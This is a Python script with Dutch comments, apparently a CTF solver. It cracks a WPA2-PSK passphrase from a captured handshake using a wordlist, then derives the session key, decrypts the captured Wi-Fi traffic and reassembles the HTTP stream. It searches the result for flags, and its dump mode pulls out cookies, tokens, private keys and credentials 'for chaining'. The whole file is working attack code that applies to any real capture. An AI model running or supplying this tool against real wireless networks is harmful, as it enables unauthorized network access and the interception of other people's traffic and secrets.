#!/usr/bin/env python3
"""
wpa_crack.py - WPA2-PSK kraken uit een pcap + wordlist, en de versleutelde
HTTP-response ontsleutelen. Werkt op NIEUWE captures.

Benodigd:  pip install scapy pycryptodome

GEBRUIK:
  python3 wpa_crack.py handshake.pcap wordlist.txt
Opties: --ssid NAAM (anders uit beacon), --flag-regex, --no-decrypt

=== HOE HET WERKT ===
1) PMK  = PBKDF2-HMAC-SHA1(passphrase, SSID, 4096, 32)      (per kandidaat)
2) PTK  = PRF-512(PMK, "Pairwise key expansion",
                  min(AP,STA)|max(AP,STA)|min(ANonce,SNonce)|max(ANonce,SNonce))
   KCK=PTK[0:16], KEK=[16:32], TK=[32:48]
3) MIC-check: HMAC(KCK, M2-met-MIC-op-nul). Klopt -> juiste passphrase.
4) Decryptie: elk CCMP-dataframe met AES-CCM (TK), nonce+AAD uit de 802.11-header.
   Een geldige handshake-MIC beschermt de DATA niet; die staat los versleuteld.
"""
import sys, hmac, hashlib, binascii, re, itertools, argparse
from scapy.all import rdpcap, Dot11, Dot11Beacon, Dot11Elt, Dot11QoS, EAPOL, IP, TCP
from scapy.layers.dot11 import Dot11CCMP
try:
    from Crypto.Cipher import AES
    from Crypto.Hash import CMAC
except ImportError:
    AES=None

def mb(m): return binascii.unhexlify(m.replace(":",""))

def find_handshake(pkts, ssid_arg):
    ssid=ssid_arg; m1=m2=None; ap=sta=None
    for p in pkts:
        if ssid is None and p.haslayer(Dot11Beacon) and p.haslayer(Dot11Elt):
            el=p[Dot11Elt]
            while isinstance(el,Dot11Elt):
                if el.ID==0:
                    try: ssid=el.info.decode()
                    except: ssid=el.info
                    break
                el=el.payload if isinstance(el.payload,Dot11Elt) else None
        if p.haslayer(EAPOL):
            b=bytes(p[EAPOL]); ki=int.from_bytes(b[5:7],"big")
            mic_set=bool(ki & 0x0100); ack=bool(ki & 0x0080); inst=bool(ki & 0x0040)
            if (not mic_set) and ack and m1 is None:        # M1: ANonce van AP
                m1=p; ap=p[Dot11].addr2; sta=p[Dot11].addr1
            elif mic_set and (not ack) and (not inst) and m2 is None:  # M2: SNonce+MIC
                m2=p
    return ssid, ap, sta, m1, m2

def crack(ssid, ap, sta, m1, m2, words):
    b1=bytes(m1[EAPOL]); b2=bytes(m2[EAPOL])
    anonce=b1[17:49]; snonce=b2[17:49]; mic=b2[81:97]
    ver=int.from_bytes(b2[5:7],"big") & 7
    z=b2[:81]+b"\x00"*16+b2[97:]
    AA,SPA=mb(ap),mb(sta)
    B=min(AA,SPA)+max(AA,SPA)+min(anonce,snonce)+max(anonce,snonce)
    A=b"Pairwise key expansion"
    def prf(pmk):
        R=b""; i=0
        while len(R)<64: R+=hmac.new(pmk,A+b"\x00"+B+bytes([i]),hashlib.sha1).digest(); i+=1
        return R[:64]
    def micf(kck,data):
        if ver==1: return hmac.new(kck,data,hashlib.md5).digest()[:16]
        if ver==3: return CMAC.new(kck,ciphermod=AES).update(data).digest()[:16]
        return hmac.new(kck,data,hashlib.sha1).digest()[:16]
    for pw in words:
        pw=pw.strip()
        if not pw: continue
        pmk=hashlib.pbkdf2_hmac("sha1",pw.encode(),ssid.encode() if isinstance(ssid,str) else ssid,4096,32)
        ptk=prf(pmk)
        if micf(ptk[:16],z)==mic: return pw, ptk
    return None,None

def ccmp_variants():
    for fc0,fc1,sc,pn in itertools.product([0x8f,0xff],[0xc7,0xff],["real","zero"],["le","be"]):
        yield fc0,fc1,sc,pn
def try_decrypt(p,tk,var):
    fc0,fc1,sc,pn=var; d=p[Dot11]; c=p[Dot11CCMP]; raw=bytes(d)
    f=bytearray(raw[:2]); f[0]&=fc0; f[1]&=fc1
    scv=raw[22:24] if sc=="real" else b"\x00\x00"
    aad=bytes(f)+mb(d.addr1)+mb(d.addr2)+mb(d.addr3)+scv
    tid=p[Dot11QoS].TID&0x0f if p.haslayer(Dot11QoS) else 0
    P=[c.PN0,c.PN1,c.PN2,c.PN3,c.PN4,c.PN5]
    pnb=bytes(P) if pn=="le" else bytes(P[::-1])
    nonce=bytes([tid])+mb(d.addr2)+pnb
    ct=bytes(c.data)
    ci=AES.new(tk,AES.MODE_CCM,nonce=nonce,mac_len=8); ci.update(aad)
    return ci.decrypt_and_verify(ct[:-8],ct[-8:])

def decrypt_http(pkts, tk, flagre):
    frames=[p for p in pkts if p.haslayer(Dot11CCMP)]
    var=None
    for v in ccmp_variants():                  # kies de AAD/nonce-variant die verifieert
        try: try_decrypt(frames[0],tk,v); var=v; break
        except Exception: pass
    if var is None: return None,"geen CCMP-variant verifieerde"
    segs={}
    for p in frames:
        try: pt=try_decrypt(p,tk,var)
        except Exception: continue
        ip=IP(pt[8:])
        if ip.haslayer(TCP) and bytes(ip[TCP].payload):
            segs[ip[TCP].seq]=bytes(ip[TCP].payload)
    stream=b"".join(segs[s] for s in sorted(segs)).decode("latin1")
    m=re.search(flagre,stream)
    return (m.group(0) if m else None), stream

_SECRET_PATTERNS=[
    (re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----[\s\S]*?-----END [A-Z ]*PRIVATE KEY-----"),"PRIVATE KEY"),
    (re.compile(r"eyJ[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]*"),"JWT"),
    (re.compile(r"(?i)authorization:\s*[^\r\n]+"),"auth header"),
    (re.compile(r"(?i)(set-)?cookie:\s*[^\r\n]+"),"cookie"),
    (re.compile(r"(?i)(password|passwd|pwd|secret|token|api[_-]?key|user(name)?)\s*[=:]\s*[^\s&\"'<>]+"),"credential"),
    (re.compile(r"(cns|CTF|flag)\{[^}]*\}"),"flag"),
]
def highlight_secrets(text):
    found=[]
    for rx,label in _SECRET_PATTERNS:
        for m in rx.finditer(text): found.append((label,m.group(0)[:200]))
    if found:
        print("\n=== INTERESSANTE GEHEIMEN (voor chaining) ===")
        seen=set()
        for label,val in found:
            if (label,val) in seen: continue
            seen.add((label,val)); print(f"  [{label}] {val}")
    else: print("\n(geen opvallende geheimen; scroll zelf door de dump)")

def main():
    ap=argparse.ArgumentParser()
    ap.add_argument("pcap"); ap.add_argument("wordlist")
    ap.add_argument("--ssid"); ap.add_argument("--flag-regex",default=r"cns\{[^}]*\}|CTF\{[^}]*\}|flag\{[^}]*\}")
    ap.add_argument("--no-decrypt",action="store_true")
    ap.add_argument("--dump",action="store_true",help="toon ALLES (sleutels + volledige stream) voor chaining")
    a=ap.parse_args()
    pkts=rdpcap(a.pcap)
    ssid,apm,sta,m1,m2=find_handshake(pkts,a.ssid)
    if not (ssid and m1 and m2): sys.exit("geen complete handshake gevonden")
    print(f"[*] SSID={ssid}  AP={apm}  STA={sta}")
    pw,ptk=crack(ssid,apm,sta,m1,m2,open(a.wordlist))
    if not pw: sys.exit("[-] passphrase niet in wordlist")
    print(f"[+] PASSPHRASE: {pw}")
    if a.dump:
        print(f"[+] PMK/PTK-afgeleiden: KCK={ptk[:16].hex()} KEK={ptk[16:32].hex()} TK={ptk[32:48].hex()}")
    else:
        print(f"[+] TK: {ptk[32:48].hex()}")
    if a.no_decrypt: return
    flag,stream=decrypt_http(pkts,ptk[32:48],a.flag_regex)
    if a.dump:
        print("\n=== VOLLEDIGE ONTSLEUTELDE STREAM ===\n"+stream)
        highlight_secrets(stream)
    else:
        idx=stream.find("HTTP/") if stream else -1
        if idx>=0: print("\n[*] HTTP-response:\n"+stream[idx:idx+300])
    print("\n[+] FLAG:", flag or "(niet gevonden)")

if __name__=="__main__": main()
